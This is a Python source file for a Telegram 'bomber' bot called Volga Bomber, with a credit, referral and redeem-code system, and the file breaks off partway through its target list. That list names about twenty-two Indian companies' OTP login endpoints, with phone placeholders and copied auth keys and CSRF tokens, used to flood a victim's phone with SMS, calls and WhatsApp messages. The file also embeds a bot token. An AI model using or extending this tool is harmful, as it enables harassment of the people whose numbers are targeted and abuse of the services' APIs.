# -*- coding: utf-8 -*-
"""
   VOLGA BOMBER BOT — Final Fixed
   Token: 9039694484:AAFETHpizY6ECMzqoFGQl7SZIPt0A7m3EUI
   Owner: 8856309885
"""

import html, json, os, random, re, secrets, sqlite3, string, threading, time, urllib.parse
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from pathlib import Path

import requests
from requests.adapters import HTTPAdapter
import telebot
from flask import Flask, jsonify, request
from telebot.types import (InlineKeyboardButton, InlineKeyboardMarkup, ReactionTypeEmoji, ReplyKeyboardRemove, Update)

# ==================== CONFIG ====================
BASE_DIR = Path(__file__).resolve().parent
CONFIG_FILE = BASE_DIR / "config.json"
IS_VERCEL = bool(os.environ.get("VERCEL") or os.environ.get("VERCEL_ENV"))
RUNTIME_DIR = Path("/tmp") if IS_VERCEL else BASE_DIR
DB_PATH = str(RUNTIME_DIR / "volga_bomber.db")

CONFIG_LOCK = threading.RLock()
STATE_LOCK = threading.Lock()
DB_LOCK = threading.RLock()

DEFAULT_CONFIG = {
    "bot_token": "9039694484:AAFETHpizY6ECMzqoFGQl7SZIPt0A7m3EUI",
    "bot_name": "Volga Bomber",
    "powered_by": "⚡ 𝙑𝙤𝙡𝙜𝙖 𝘽𝙊𝙈𝘽𝙀𝙍 ⚡",
    "owner_id": 8856309885,
    "admin_ids": [8856309885],
    "owner_username": "@VolgaStocks",
    "owner_link": "https://t.me/VolgaStocks",
    "official_channel_link": "https://t.me/+NMkWZIXFtrszMzI9",
    "welcome_bonus_credits": 2000,
    "refer_bonus_credits": 100,
    "allowed_groups": [],
    "button_themes": {"bomber": "danger", "utility": "danger", "links": "primary", "admin": "danger"},
}

_CONFIG_CACHE = None
_CONFIG_MTIME = 0.0


def _deep_merge(base, override):
    merged = json.loads(json.dumps(base))
    for k, v in (override or {}).items():
        if isinstance(v, dict) and isinstance(merged.get(k), dict):
            merged[k] = _deep_merge(merged[k], v)
        else:
            merged[k] = v
    return merged


def load_config(force=False):
    global _CONFIG_CACHE, _CONFIG_MTIME
    with CONFIG_LOCK:
        mtime = CONFIG_FILE.stat().st_mtime if CONFIG_FILE.exists() else 0.0
        if not force and _CONFIG_CACHE is not None and mtime == _CONFIG_MTIME:
            return _CONFIG_CACHE
        loaded = {}
        if CONFIG_FILE.exists():
            try:
                loaded = json.loads(CONFIG_FILE.read_text(encoding="utf-8"))
            except Exception as e:
                print(f"[CONFIG WARNING] {e}")
        cfg = _deep_merge(DEFAULT_CONFIG, loaded)
        if os.environ.get("BOT_TOKEN"):
            cfg["bot_token"] = os.environ["BOT_TOKEN"].strip()
        owner_id = int(cfg.get("owner_id", 0) or 0)
        admins = [int(a) for a in cfg.get("admin_ids", []) if str(a).lstrip("-").isdigit()]
        if owner_id and owner_id not in admins:
            admins.insert(0, owner_id)
        cfg["admin_ids"] = admins
        _CONFIG_CACHE = cfg
        _CONFIG_MTIME = mtime
        return _CONFIG_CACHE


def save_config(cfg):
    global _CONFIG_CACHE, _CONFIG_MTIME
    with CONFIG_LOCK:
        _CONFIG_CACHE = cfg
        try:
            tmp = CONFIG_FILE.with_suffix(".tmp")
            tmp.write_text(json.dumps(cfg, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
            os.replace(tmp, CONFIG_FILE)
            _CONFIG_MTIME = CONFIG_FILE.stat().st_mtime
        except Exception as e:
            print(f"[CONFIG SAVE WARNING] {e}")


CFG = load_config(force=True)
BOT_TOKEN = CFG["bot_token"]
TG_API_BASE = f"https://api.telegram.org/bot{BOT_TOKEN}"


# ==================== HTTP ====================
def _build_pooled_session(pool_size=64):
    sess = requests.Session()
    adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size, max_retries=1)
    sess.mount("https://", adapter)
    sess.mount("http://", adapter)
    return sess


TG_HTTP = _build_pooled_session(32)
API_HTTP = _build_pooled_session(64)
bot = telebot.TeleBot(BOT_TOKEN, threaded=True, num_threads=32)

USER_STATE = {}
JOIN_CACHE = {}
JOIN_CACHE_TTL = 120
BOT_USERNAME_CACHE = None
BOMBER_ACTIVE = {}
BOMBER_TEMP = {}

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
    "Accept": "application/json, text/plain, */*",
}


# ==================== CONFIG ACCESSORS ====================
def cfg_bot_name():
    return str(load_config().get("bot_name", "Volga Bomber"))


def cfg_powered_by():
    return str(load_config().get("powered_by", "⚡ 𝙑𝙤𝙡𝙜𝙖 𝘽𝙊𝙈𝘽𝙀𝙍 ⚡"))


def cfg_owner_id():
    return int(load_config().get("owner_id", 8856309885))


def cfg_admin_ids():
    return [int(x) for x in load_config().get("admin_ids", [8856309885])]


def cfg_owner_username():
    return str(load_config().get("owner_username", "@VolgaStocks"))


def cfg_owner_link():
    return str(load_config().get("owner_link", "https://t.me/VolgaStocks"))


def cfg_channel_link():
    return str(load_config().get("official_channel_link", "https://t.me/+NMkWZIXFtrszMzI9"))


def cfg_welcome_bonus():
    return int(load_config().get("welcome_bonus_credits", 2000))


def cfg_refer_bonus():
    return int(load_config().get("refer_bonus_credits", 100))


def cfg_allowed_groups():
    return [int(g) for g in load_config().get("allowed_groups", []) if str(g).lstrip("-").isdigit()]


def cfg_btn_theme(group):
    themes = load_config().get("button_themes", {})
    val = str(themes.get(group, "default")).lower().strip()
    return val if val in ("primary", "success", "danger") else None


def is_owner(uid):
    return int(uid) == cfg_owner_id()


def is_admin(uid):
    return int(uid) in cfg_admin_ids() or is_owner(uid)


def is_group_allowed(chat_id):
    allowed = cfg_allowed_groups()
    if not allowed:
        return False
    return int(chat_id) in allowed


# ==================== DB ====================
def get_db_conn():
    conn = sqlite3.connect(DB_PATH, timeout=30, check_same_thread=False)
    conn.execute("PRAGMA journal_mode=WAL;")
    conn.execute("PRAGMA synchronous=NORMAL;")
    return conn


def init_db():
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("""CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY, username TEXT DEFAULT '', first_name TEXT DEFAULT '',
            credits INTEGER DEFAULT 0, bombs_used INTEGER DEFAULT 0,
            referrals INTEGER DEFAULT 0, referred_by INTEGER DEFAULT NULL,
            pending_referrer INTEGER DEFAULT NULL, joined_channels INTEGER DEFAULT 0,
            welcome_claimed INTEGER DEFAULT 0, premium_expiry REAL DEFAULT 0,
            joined_at TEXT DEFAULT ''
        )""")
        c.execute("""CREATE TABLE IF NOT EXISTS redeem_codes (
            code TEXT PRIMARY KEY, credits INTEGER NOT NULL, uses_left INTEGER NOT NULL,
            max_uses INTEGER NOT NULL DEFAULT 1, created_at TEXT DEFAULT ''
        )""")
        c.execute("""CREATE TABLE IF NOT EXISTS redeem_claims (
            code TEXT NOT NULL, user_id INTEGER NOT NULL, claimed_at TEXT DEFAULT '',
            PRIMARY KEY (code, user_id)
        )""")
        c.execute("""CREATE TABLE IF NOT EXISTS force_joins (
            id INTEGER PRIMARY KEY AUTOINCREMENT, channel_id TEXT UNIQUE NOT NULL,
            link TEXT NOT NULL, title TEXT NOT NULL
        )""")
        conn.commit()
        conn.close()


init_db()


def set_state(cid, st):
    with STATE_LOCK:
        USER_STATE[cid] = st


def get_state(cid):
    with STATE_LOCK:
        return USER_STATE.get(cid)


def pop_state(cid):
    with STATE_LOCK:
        return USER_STATE.pop(cid, None)


def get_user(uid):
    with DB_LOCK:
        conn = get_db_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT * FROM users WHERE user_id = ?", (int(uid),))
        row = c.fetchone()
        conn.close()
        return dict(row) if row else None


def register_or_update_user(uid, username="", first_name=""):
    uname = (username or "").lstrip("@").strip()
    fname = (first_name or "").strip()
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    welcome = cfg_welcome_bonus()
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("SELECT user_id FROM users WHERE user_id = ?", (int(uid),))
        exists = c.fetchone() is not None
        if not exists:
            c.execute("""INSERT INTO users (user_id, username, first_name, credits, welcome_claimed, joined_at)
                         VALUES (?, ?, ?, ?, 1, ?)""", (int(uid), uname, fname, welcome, now_str))
            conn.commit()
            conn.close()
            return True
        if uname or fname:
            c.execute("""UPDATE users SET
                         username = CASE WHEN ? != '' THEN ? ELSE username END,
                         first_name = CASE WHEN ? != '' THEN ? ELSE first_name END
                         WHERE user_id = ?""", (uname, uname, fname, fname, int(uid)))
            conn.commit()
        conn.close()
        return False


def get_credits(uid):
    u = get_user(uid)
    return int(u.get("credits", 0)) if u else 0


def adjust_credits(uid, delta):
    register_or_update_user(uid)
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("SELECT credits FROM users WHERE user_id = ?", (int(uid),))
        row = c.fetchone()
        cur = int(row[0]) if row else 0
        new_bal = max(0, cur + int(delta))
        c.execute("UPDATE users SET credits = ? WHERE user_id = ?", (new_bal, int(uid)))
        conn.commit()
        conn.close()
        return new_bal


def increment_bombs_count(uid, count=1):
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("UPDATE users SET bombs_used = COALESCE(bombs_used, 0) + ? WHERE user_id = ?", (count, int(uid)))
        conn.commit()
        conn.close()


# ==================== PREMIUM ====================
def is_premium(uid):
    u = get_user(uid)
    if not u:
        return False
    exp = float(u.get("premium_expiry") or 0)
    return exp == -1 or exp > time.time()


def get_premium_label(uid):
    if is_owner(uid):
        return "OWNER (UNLIMITED)"
    if is_admin(uid):
        return "ADMIN (UNLIMITED)"
    u = get_user(uid)
    if not u:
        return "FREE USER"
    exp = float(u.get("premium_expiry") or 0)
    if exp == -1:
        return "VIP PREMIUM (LIFETIME)"
    if exp > time.time():
        rem = int(exp - time.time())
        return f"VIP PREMIUM ({rem//86400}D {(rem%86400)//3600}H {(rem%3600)//60}M)"
    return "FREE USER"


def set_premium(uid, days):
    register_or_update_user(uid)
    expiry = -1.0 if days <= 0 else (time.time() + days * 86400)
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("UPDATE users SET premium_expiry = ? WHERE user_id = ?", (expiry, int(uid)))
        conn.commit()
        conn.close()
    return expiry


def remove_premium(uid):
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("UPDATE users SET premium_expiry = 0 WHERE user_id = ?", (int(uid),))
        conn.commit()
        conn.close()


def list_premium_users():
    now = time.time()
    with DB_LOCK:
        conn = get_db_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT * FROM users WHERE premium_expiry = -1 OR premium_expiry > ? ORDER BY premium_expiry DESC", (now,))
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows


# ==================== REFERRAL ====================
def get_bot_username():
    global BOT_USERNAME_CACHE
    if not BOT_USERNAME_CACHE:
        try:
            BOT_USERNAME_CACHE = bot.get_me().username or ""
        except:
            BOT_USERNAME_CACHE = ""
    return BOT_USERNAME_CACHE


def get_referral_link(uid):
    uname = get_bot_username()
    return f"https://t.me/{uname}?start=ref_{uid}" if uname else f"https://t.me/?start=ref_{uid}"


def save_pending_referrer_if_brand_new(uid, ref_id, is_brand_new):
    if not is_brand_new or not ref_id or int(ref_id) == int(uid):
        return
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("SELECT user_id FROM users WHERE user_id = ?", (int(ref_id),))
        if c.fetchone():
            c.execute("UPDATE users SET pending_referrer = ? WHERE user_id = ? AND referred_by IS NULL", (int(ref_id), int(uid)))
            conn.commit()
        conn.close()


def process_referral_reward(uid):
    u = get_user(uid)
    if not u or u.get("joined_channels"):
        return
    pending_ref = u.get("pending_referrer")
    credited_ref = None
    reward = cfg_refer_bonus()
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("UPDATE users SET joined_channels = 1, pending_referrer = NULL WHERE user_id = ?", (int(uid),))
        if pending_ref and int(pending_ref) != int(uid) and not u.get("referred_by"):
            ref_id = int(pending_ref)
            c.execute("SELECT user_id FROM users WHERE user_id = ?", (ref_id,))
            if c.fetchone():
                c.execute("UPDATE users SET referred_by = ? WHERE user_id = ?", (ref_id, int(uid)))
                c.execute("""UPDATE users SET referrals = COALESCE(referrals, 0) + 1,
                             credits = COALESCE(credits, 0) + ? WHERE user_id = ?""", (reward, ref_id))
                credited_ref = ref_id
        conn.commit()
        conn.close()
    if credited_ref:
        ref_user = get_user(credited_ref) or {}
        new_bal = int(ref_user.get("credits", 0))
        total_refs = int(ref_user.get("referrals", 0))
        notif = format_modern_msg("NEW REFERRAL VERIFIED!", "<i>Brand-new user joined!</i>", [
            f"👤 <b>User ID:</b> <code>{uid}</code>",
            f"🪙 <b>Reward:</b> +{reward} Credits",
            f"💰 <b>Balance:</b> <b>{new_bal} Credits</b>",
            f"👥 <b>Total Refs:</b> <b>{total_refs}</b>",
        ], use_quote=True)
        sent = safe_send_message(credited_ref, notif)
        if sent:
            trigger_reaction_4s(credited_ref, sent.message_id, "🎉")


# ==================== FORCE JOIN ====================
def get_force_joins():
    with DB_LOCK:
        conn = get_db_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT * FROM force_joins ORDER BY id ASC")
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows


def add_force_join(ch_id, link, title):
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("INSERT OR REPLACE INTO force_joins (channel_id, link, title) VALUES (?, ?, ?)",
                  (ch_id.strip(), link.strip(), title.strip()))
        conn.commit()
        conn.close()
    JOIN_CACHE.clear()


def delete_force_join(identifier):
    rows = get_force_joins()
    if not rows:
        return None
    if identifier.lower() == "all":
        with DB_LOCK:
            conn = get_db_conn()
            c = conn.cursor()
            c.execute("DELETE FROM force_joins")
            conn.commit()
            conn.close()
        JOIN_CACHE.clear()
        return "ALL"
    target_ch = None
    if identifier.isdigit() and 1 <= int(identifier) <= len(rows):
        target_ch = rows[int(identifier) - 1]
    else:
        clean_id = identifier.strip().lower().lstrip("@")
        for r in rows:
            if r["channel_id"].lower().lstrip("@") == clean_id or r["channel_id"] == identifier.strip():
                target_ch = r
                break
    if not target_ch:
        return None
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("DELETE FROM force_joins WHERE id = ?", (target_ch["id"],))
        conn.commit()
        conn.close()
    JOIN_CACHE.clear()
    return target_ch


def _check_single_channel(ch_str, uid):
    ch_str = str(ch_str).strip()
    try:
        chat_id = int(ch_str) if ch_str.lstrip("-").isdigit() else (ch_str if ch_str.startswith("@") else f"@{ch_str}")
        member = bot.get_chat_member(chat_id, uid)
        if member.status in ("creator", "administrator", "member") or (
            member.status == "restricted" and getattr(member, "is_member", False)
        ):
            return True
    except Exception:
        pass
    return False


def check_all_force_joins(uid):
    if is_admin(uid):
        return True
    channels = get_force_joins()
    if not channels:
        return True
    now = time.time()
    if uid in JOIN_CACHE and (now - JOIN_CACHE[uid]) < JOIN_CACHE_TTL:
        return True
    for ch in channels:
        if not _check_single_channel(ch["channel_id"], uid):
            JOIN_CACHE.pop(uid, None)
            return False
    JOIN_CACHE[uid] = now
    return True


# ==================== REDEEM ====================
def generate_volga_secret_code(secret_len=8):
    alphabet = string.ascii_uppercase + string.digits
    return f"VOLGA+{''.join(secrets.choice(alphabet) for _ in range(secret_len))}"


def create_redeem_code(credits, uses, custom_code=None):
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    if custom_code:
        clean_code = custom_code.upper().strip()
        if not clean_code.startswith("VOLGA+"):
            clean_code = f"VOLGA+{clean_code}"
    else:
        clean_code = generate_volga_secret_code(8)
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        if not custom_code:
            while True:
                c.execute("SELECT 1 FROM redeem_codes WHERE code = ?", (clean_code,))
                if not c.fetchone():
                    break
                clean_code = generate_volga_secret_code(8)
        c.execute("""INSERT OR REPLACE INTO redeem_codes (code, credits, uses_left, max_uses, created_at)
                     VALUES (?, ?, ?, ?, ?)""", (clean_code, int(credits), int(uses), int(uses), now_str))
        conn.commit()
        conn.close()
    return clean_code


def list_active_redeem_codes():
    with DB_LOCK:
        conn = get_db_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT * FROM redeem_codes WHERE uses_left > 0 ORDER BY created_at DESC")
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
        return rows


def redeem_code_for_user(uid, raw_code):
    code_up = (raw_code or "").upper().strip()
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("SELECT credits, uses_left FROM redeem_codes WHERE code = ?", (code_up,))
        row = c.fetchone()
        if not row:
            conn.close()
            return False, "Invalid or expired redeem code!"
        credits, uses_left = int(row[0]), int(row[1])
        if uses_left <= 0:
            c.execute("DELETE FROM redeem_codes WHERE code = ?", (code_up,))
            conn.commit()
            conn.close()
            return False, "Code already fully claimed!"
        c.execute("SELECT 1 FROM redeem_claims WHERE code = ? AND user_id = ?", (code_up, int(uid)))
        if c.fetchone():
            conn.close()
            return False, "You have already claimed this code!"
        c.execute("INSERT INTO redeem_claims (code, user_id, claimed_at) VALUES (?, ?, ?)", (code_up, int(uid), now_str))
        new_uses = uses_left - 1
        if new_uses <= 0:
            c.execute("DELETE FROM redeem_codes WHERE code = ?", (code_up,))
        else:
            c.execute("UPDATE redeem_codes SET uses_left = ? WHERE code = ?", (new_uses, code_up))
        conn.commit()
        conn.close()
    new_bal = adjust_credits(uid, credits)
    return True, (credits, new_bal, new_uses)


# ==================== UI HELPERS ====================
DIVIDER = "━━━━━━━━━━━━━━━━━━━━"
_SMALL_CAPS_MAP = str.maketrans("abcdefghijklmnopqrstuvwxyz", "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢ")


def sc(text):
    return str(text).translate(_SMALL_CAPS_MAP)


def owner_footer_line():
    return f"👑 Owner: {html.escape(cfg_owner_username())}"


def powered_by_line():
    return f"⚡ <i>{sc('Powered by')}</i> {html.escape(cfg_powered_by())}"


def progress_bar(current, total=10, width=10):
    if total <= 0:
        pct, filled = 0, 0
    else:
        ratio = max(0.0, min(1.0, float(current) / float(total)))
        pct = int(round(ratio * 100))
        filled = int(round(ratio * width))
    return f"[{'▮' * filled}{'▯' * (width - filled)}] {pct}%"


def format_modern_msg(header, subtitle="", body_lines=None, footer="", use_quote=False):
    clean_header = header.strip()
    if clean_header and clean_header[0].isalnum():
        clean_header = f"💎 {clean_header}"
    parts = [f"<b>{sc(clean_header)}</b>", DIVIDER]
    if subtitle:
        parts.append(subtitle)
    if body_lines:
        joined = "\n".join(str(line) for line in body_lines)
        parts.append(f"<blockquote>{joined}</blockquote>" if use_quote else joined)
    if footer:
        parts.append(DIVIDER)
        parts.append(f"⚡ <b>{sc(footer)}</b>")
    parts.append(f"\n{powered_by_line()}")
    return "\n".join(parts)


class _SimpleMsg:
    def __init__(self, msg_dict):
        self.message_id = msg_dict.get("message_id")
        self.raw = msg_dict


class ColoredInlineButton(InlineKeyboardButton):
    def __init__(self, text, style=None, copy_text=None, **kwargs):
        super().__init__(text, **kwargs)
        self.style = style
        self.copy_text_val = copy_text

    def to_dict(self):
        d = super().to_dict()
        if self.style in ("primary", "success", "danger"):
            d["style"] = self.style
        if self.copy_text_val:
            d["copy_text"] = {"text": str(self.copy_text_val)}
        return d


def make_btn(text, style=None, callback_data=None, url=None, copy_text=None):
    kwargs = {}
    if callback_data:
        kwargs["callback_data"] = callback_data
    if url:
        kwargs["url"] = url
    return ColoredInlineButton(sc(text), style=style, copy_text=copy_text, **kwargs)


def serialize_markup(reply_markup):
    if reply_markup is None:
        return None
    if isinstance(reply_markup, dict):
        return reply_markup
    if isinstance(reply_markup, InlineKeyboardMarkup):
        return {"inline_keyboard": [[btn.to_dict() for btn in row] for row in reply_markup.keyboard]}
    return None


def _strip_button_styles(reply_markup):
    return {"inline_keyboard": [[{k: v for k, v in b.items() if k != "style"} for b in row] for row in reply_markup.get("inline_keyboard", [])]}


def _strip_markup_styles(reply_markup):
    if not isinstance(reply_markup, InlineKeyboardMarkup):
        return reply_markup
    clean_kb = InlineKeyboardMarkup()
    for row in reply_markup.keyboard:
        clean_kb.row(*[InlineKeyboardButton(text=btn.text, url=getattr(btn, "url", None), callback_data=getattr(btn, "callback_data", None)) for btn in row])
    return clean_kb


def tg_api(method, payload):
    try:
        resp = TG_HTTP.post(f"{TG_API_BASE}/{method}", json=payload, timeout=15)
        data = resp.json()
        if data.get("ok"):
            return data.get("result")
        desc = str(data.get("description", ""))
        if "reply_markup" in payload and "style" in desc.lower():
            retry = dict(payload)
            retry["reply_markup"] = _strip_button_styles(payload["reply_markup"])
            resp2 = TG_HTTP.post(f"{TG_API_BASE}/{method}", json=retry, timeout=15)
            data2 = resp2.json()
            if data2.get("ok"):
                return data2.get("result")
        print(f"[TG API ERR] {method}: {data.get('description')}")
        return None
    except Exception as e:
        print(f"[TG API EXC] {method}: {e}")
        return None


def fast_answer_cb(call_id, text="", show_alert=False):
    try:
        TG_HTTP.post(f"{TG_API_BASE}/answerCallbackQuery", json={"callback_query_id": call_id, "text": text, "show_alert": show_alert}, timeout=5)
    except Exception:
        pass


def send_draft(chat_id, draft_id, text):
    return tg_api("sendMessageDraft", {"chat_id": chat_id, "draft_id": draft_id, "text": text, "parse_mode": "HTML"}) is not None


def send_ui(chat_id, text, reply_markup=None, preview_url="", reply_to_message_id=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    s = serialize_markup(reply_markup)
    if s:
        payload["reply_markup"] = s
    if reply_to_message_id:
        payload["reply_to_message_id"] = reply_to_message_id
    if preview_url:
        payload["link_preview_options"] = {"is_disabled": False, "url": preview_url, "prefer_large_media": True, "show_above_text": True}
    else:
        payload["link_preview_options"] = {"is_disabled": True}
    res = tg_api("sendMessage", payload)
    return _SimpleMsg(res) if res else None


def edit_ui(chat_id, message_id, text, reply_markup=None, is_media=False):
    s = serialize_markup(reply_markup)
    if is_media:
        payload = {"chat_id": chat_id, "message_id": message_id, "caption": text, "parse_mode": "HTML"}
        if s:
            payload["reply_markup"] = s
        return tg_api("editMessageCaption", payload)
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML", "link_preview_options": {"is_disabled": True}}
    if s:
        payload["reply_markup"] = s
    return tg_api("editMessageText", payload)


def safe_send_message(chat_id, text, reply_markup=None, reply_to_message_id=None, preview_url=""):
    sent = send_ui(chat_id, text, reply_markup=reply_markup, preview_url=preview_url, reply_to_message_id=reply_to_message_id)
    if sent:
        return sent
    try:
        return bot.send_message(chat_id, text, parse_mode="HTML",
                                reply_markup=_strip_markup_styles(reply_markup) if reply_markup else None,
                                disable_web_page_preview=not bool(preview_url), reply_to_message_id=reply_to_message_id)
    except Exception as e:
        print(f"[SEND ERR] {e}")
        return None


def safe_edit_or_send(chat_id, message_id, text, reply_markup=None, is_media=False):
    if message_id:
        res = edit_ui(chat_id, message_id, text, reply_markup=reply_markup, is_media=is_media)
        if res is not None:
            return message_id
    sent = safe_send_message(chat_id, text, reply_markup=reply_markup)
    return sent.message_id if sent else None


FLOW_REACTIONS = ["⚡", "🔥", "💣", "💥", "🚀", "🎉"]


def _reaction_hold_worker(chat_id, message_id, emoji, hold_seconds=4.0):
    try:
        bot.set_message_reaction(chat_id, message_id, [ReactionTypeEmoji(emoji)], is_big=True)
        time.sleep(hold_seconds)
        bot.set_message_reaction(chat_id, message_id, [])
    except Exception:
        pass


def trigger_reaction_4s(chat_id, message_id, emoji=None):
    if not message_id:
        return
    chosen = emoji if emoji else random.choice(FLOW_REACTIONS)
    threading.Thread(target=_reaction_hold_worker, args=(chat_id, message_id, chosen, 4.0), daemon=True).start()


def trigger_ghost_reaction_first(chat_id, message_id):
    if not message_id:
        return
    threading.Thread(target=_reaction_hold_worker, args=(chat_id, message_id, "👻", 4.0), daemon=True).start()


# ==================== BOMBER ENDPOINTS ====================
BOMBER_APIS = [
    {"name": "Zomato_Call", "method": "POST", "url": "https://www.zomato.com/php/asyncLogin.php", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": "phone={phone}"},
    {"name": "Swiggy_Call", "method": "POST", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "headers": {"Content-Type": "application/json"}, "json": {"mobile": "{phone}"}},
    {"name": "MagicPin_Call", "method": "POST", "url": "https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/", "headers": {"Content-Type": "application/json", "auth-secret-key": "kQLMCQBrfevxhzuPpFWT", "origin": "https://magicpin.in", "referer": "https://magicpin.in/"}, "json": {"phoneNumber": "91{phone}", "authMethod": "call", "token": ""}},
    {"name": "Refyne_Call", "method": "POST", "url": "https://prod-api.refyne.co.in/auth/v3/send-otp", "headers": {"Content-Type": "application/json"}, "json": {"channel": "IVR", "recipient": "{phone}"}},
    {"name": "MuscleBlaze_WA", "method": "GET", "url": "https://www.muscleblaze.com/veronica/user/validate/whatsapp/9/{phone}/signup?plt=2&st=9", "headers": {"HKAUTH": "396144437|9l7fQT5m5HJtTrXqRZiWdQ==", "pageuri": "/", "st": "9", "plt": "2"}},
    {"name": "KPN_WhatsApp", "method": "POST", "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB", "headers": {"Content-Type": "application/json"}, "json": {"phone_number": {"number": "{phone}", "country_code": "+91"}}},
    {"name": "HERE_WA", "method": "POST", "url": "https://app-api.here.co.in/users/v1/customer-portal/send-otp-for-portal", "headers": {"Content-Type": "application/json"}, "json": {"mobile": "{phone}", "countryCodeId": "b43569eb-6798-43fb-8d27-47d55d7c544b", "source": "whatsapp"}},
    {"name": "VisitApp_WA", "method": "POST", "url": "https://api.getvisitapp.com/v3/new-auth/login-phone", "headers": {"Content-Type": "application/json"}, "json": {"channel": "whatsapp", "resend": True, "countryCode": 91, "phone": "{phone}", "platform": "WEB"}},
    {"name": "Havells_WA", "method": "POST", "url": "https://havells.com/otplogin/account/otploginpost/", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": "form_key=GvFYqgGVWCkuLoNT&mobile_number={phone}&is_whatsapp_promo=on"},
    {"name": "Refyne_WA", "method": "POST", "url": "https://prod-api.refyne.co.in/auth/v3/send-otp", "headers": {"Content-Type": "application/json"}, "json": {"channel": "WHATSAPP", "recipient": "{phone}"}},
    {"name": "NoBroker", "method": "POST", "url": "https://www.nobroker.in/api/v3/account/otp/send", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": "phone={phone}&countryCode=IN"},
    {"name": "Housing", "method": "POST", "url": "https://login.housing.com/api/v2/send-otp", "headers": {"Content-Type": "application/json"}, "json": {"phone": "{phone}", "country_url_name": "in"}},
    {"name": "Swiggy_SMS", "method": "POST", "url": "https://www.swiggy.com/mapi/auth/sms-otp", "headers": {"Content-Type": "application/json", "origin": "https://www.swiggy.com", "referer": "https://www.swiggy.com/auth"}, "json": {"mobile": "{phone}", "_csrf": "wYqwp6Boyjtu-la46bXHvrfnJrrsKmi4MmM3RTGk"}},
    {"name": "Revv", "method": "POST", "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init", "headers": {"Content-Type": "application/json"}, "json": {"mobile": "{phone}", "deviceType": "website"}},
    {"name": "GoKwik", "method": "POST", "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "headers": {"Content-Type": "application/json", "origin": "https://gokwik.co", "referer": "https://gokwik.co/"}, "json": {"phone": "{phone}", "country": "in"}},
    {"name": "RupeeLending", "method": "POST", "url": "https://rupeelending.com/apply-now/send-otp", "headers": {"Content-Type": "application/json", "origin": "https://rupeelending.com", "referer": "https://rupeelending.com/apply-now"}, "json": {"mobile": "{phone}"}},
    {"name": "Univest", "method": "GET", "url": "https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}", "headers": {"origin": "https://univest.in", "referer": "https://univest.in/"}},
    {"name": "Zepto", "method": "POST", "url": "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/", "headers": {"Content-Type": "application/json", "origin": "https://www.zepto.com", "referer": "https://www.zepto.com/", "X-Requested-With": "via.bolte"}, "json": {"mobileNumber": "{phone}"}},
    {"name": "MuscleBlaze", "method": "GET", "url": "https://www.muscleblaze.com/veronica/user/validate/9/{phone}/signup?plt=2&st=9", "headers": {"origin": "https://www.muscleblaze.com", "referer": "https://www.muscleblaze.com/", "HKAUTH": "396144437|9l7fQT5m5HJtTrXqRZiWdQ==", "pageuri": "/", "st": "9", "plt": "2"}},
    {"name": "MuthootFinance", "method": "POST", "url": "https://www.muthootfinance.com/smsapi.php", "headers": {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://www.muthootfinance.com", "referer": "https://www.muthootfinance.com/services/Insta-OD/"}, "data": "mobile={phone}&pin=Xmd6TERfO1haXjo3"},
    {"name": "TataCapital_HL", "method": "POST", "url": "https://hlonline.tatacapital.com/APILayer/dlp/otp/services/generateOtp", "headers": {"Content-Type": "application/json", "origin": "https://www.tatacapital.com", "referer": "https://www.tatacapital.com/"}, "json": {"mobileNumber": "{phone}", "isNew": 1, "deviceOs": "web", "sourceName": "Website", "webOsCapture": "Linux aarch64", "deviceCapture": "Web-Android"}},
    {"name": "Apna", "method": "POST", "url": "https://production.apna.co/api/userprofile/v1/otp/", "headers": {"Content-Type": "application/json", "origin": "https://apna.co", "referer": "https://apna.co/"}, "json": {"hash_type": "original", "phone_number": "91{phone}", "retries": 0}},
